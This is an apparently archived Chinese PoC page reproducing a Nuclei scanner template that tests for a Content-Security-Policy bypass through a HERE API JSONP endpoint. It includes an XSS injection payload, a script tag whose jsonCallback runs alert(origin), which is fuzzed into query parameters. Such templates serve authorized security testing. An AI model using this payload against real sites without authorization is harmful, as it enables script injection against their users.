---
title: 'here-api-csp-bypass: Content-Security-Policy Bypass - HERE API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: here-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/here-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/msRja1Tnb-wUToMkcYE9FV-irZBTVdD-PiMwo_PA6uKnDsJ4P-5-sD_6ryUiex4v_um1w89A4GFtUOobKplfn92suG9xVWedGwbmeU1OQG0EtXo
references:
- https://github.com/renniepak/CSPBypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://mazinahmed.net/blog/bypassing-csp-by-abusing-jsonp-endpoints/
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/zigoo0/JSONBee
---

# here-api-csp-bypass: Content-Security-Policy Bypass - HERE API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/msRja1Tnb-wUToMkcYE9FV-irZBTVdD-PiMwo_PA6uKnDsJ4P-5-sD_6ryUiex4v_um1w89A4GFtUOobKplfn92suG9xVWedGwbmeU1OQG0EtXo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：here-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: here-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - HERE API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,here-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "here.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: here_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://wse.api.here.com/v8/findsequence2?apiKey=PJy8lvw9xxcCnYDFFsp8IvQB_l7ScobQmQ2xttBWfuQ&jsonCallback=alert(origin);void&mode=TransportModes"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "here_api_csp_xss == true"
# digest: 4a0a00473045022100c3f94dde24c2b6b65a8f6853699152a2141f9d3bfffe1aeefece111b38b0319102206200f25cecdcedb01d99465718dd655c80d7c32ff1c06cdbfe91c98b0b798272:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_here-api-csp-bypass-content-security-policy-bypass-here-api.yaml`](../../pocs/2025/2025_here-api-csp-bypass-content-security-policy-bypass-here-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/here-api-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://mazinahmed.net/blog/bypassing-csp-by-abusing-jsonp-endpoints/
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/zigoo0/JSONBee
